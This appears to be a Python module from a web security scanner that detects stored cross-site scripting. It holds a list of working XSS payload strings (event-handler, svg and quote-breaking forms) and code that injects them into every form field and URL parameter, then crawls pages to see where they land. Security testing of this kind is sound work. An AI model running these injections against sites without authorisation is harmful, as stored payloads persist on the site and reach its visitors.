from __future__ import annotations

from . import detect, params, payloads, waf


_STORE_SHAPES = (
    '"><img src=x id={mk} onerror=alert(1)>',
    "'><img src=x id={mk} onerror=alert(1)>",
    '</textarea><svg id={mk} onload=alert(1)>',
    '</title><svg id={mk} onload=alert(1)>',
    '</script><svg id={mk} onload=alert(1)>',
    '<svg id={mk} onload=alert(1)>',
    '" onmouseover=alert(1) id={mk} x="',
    "' onmouseover=alert(1) id={mk} x='",
    'javascript:alert(1)//{mk}',
    "';alert(1)//{mk}",
    '`;alert(1)//{mk}',
    '{mk}"><svg onload=alert(1)>',
)


def _store_payloads():
    out = []
    for shape in _STORE_SHAPES:
        mk = payloads.marker()
        out.append((mk, shape.format(mk=mk)))
    return out


def _field_value(name, values):
    if values and values.get(name):
        return values[name]
    return "1"


def inject(client, get_targets, forms, json_forms=None, max_inject=0):
    sent = []

    def full():
        return bool(max_inject) and len(sent) >= max_inject
    for form in forms or []:
        action = form["action"]
        fields = form["fields"]
        values = form.get("values")
        multipart = bool(form.get("multipart"))
        for name in fields:
            for mk, pay in _store_payloads():
                if full():
                    return sent
                body = {f: (pay if f == name else _field_value(f, values))
                        for f in fields}
                try:
                    client.post(action, body, multipart=multipart)
                except Exception:
                    continue
                sent.append({"marker": mk, "payload": pay, "source_url": action,
                             "param": name, "source_method": "POST"})
    for url in get_targets or []:
        for name in params.injectable(url):
            for mk, pay in _store_payloads():
                if full():
                    return sent
                try:
                    client.get(params.set_param(url, name, pay))
                except Exception:
                    continue
                sent.append({"marker": mk, "payload": pay, "source_url": url,
                             "param": name, "source_method": "GET"})
    for form in json_forms or []:
        action = form["action"]
        fields = form["fields"]
        values = form.get("values")
        for name in fields:
            for mk, pay in _store_payloads():
                if full():
                    return sent
                body = {f: (pay if f == name else _field_value(f, values))
                        for f in fields}
                try:
                    client.post_json(action, body)
                except Exception:
                    continue
                sent.append({"marker": mk, "payload": pay, "source_url": action,
                             "param": name, "source_method": "POST-JSON"})
    return sent


def harvest(client, pages, sent, max_pages=200):
    findings = []
    index = {s["marker"]: s for s in sent}
    seen = set()
    for page in list(pages)[:max_pages]:
        try:
            resp = client.get(page)
        except Exception:
            continue
        if waf.blocked(resp):
            continue
        try:
            body = resp.text
        except Exception:
            continue
        for mk, s in index.items():
            if mk not in body:
                continue
            if not detect.payload_lands(body, s["payload"]):
                continue
            key = (s["source_url"], s["param"], page)
            if key in seen:
                continue
            seen.add(key)
            findings.append({
                "url": page,
                "param": s["param"],
                "method": "STORED",
                "context": "html",
                "contexts": ["html"],
                "char_map": "",
                "status": getattr(resp, "status_code", 0),
                "payload": s["payload"],
                "working_payloads": [s["payload"]],
                "evidence": detect.evidence(body, mk),
                "severity": "high",
                "how": "stored",
                "source_url": s["source_url"],
                "source_method": s["source_method"],
                "verified": False,
            })
    return findings


def run(client, get_targets, forms, pages, max_pages=200, json_forms=None, max_inject=0):
    sent = inject(client, get_targets, forms, json_forms=json_forms, max_inject=max_inject)
    return harvest(client, pages, sent, max_pages=max_pages), sent
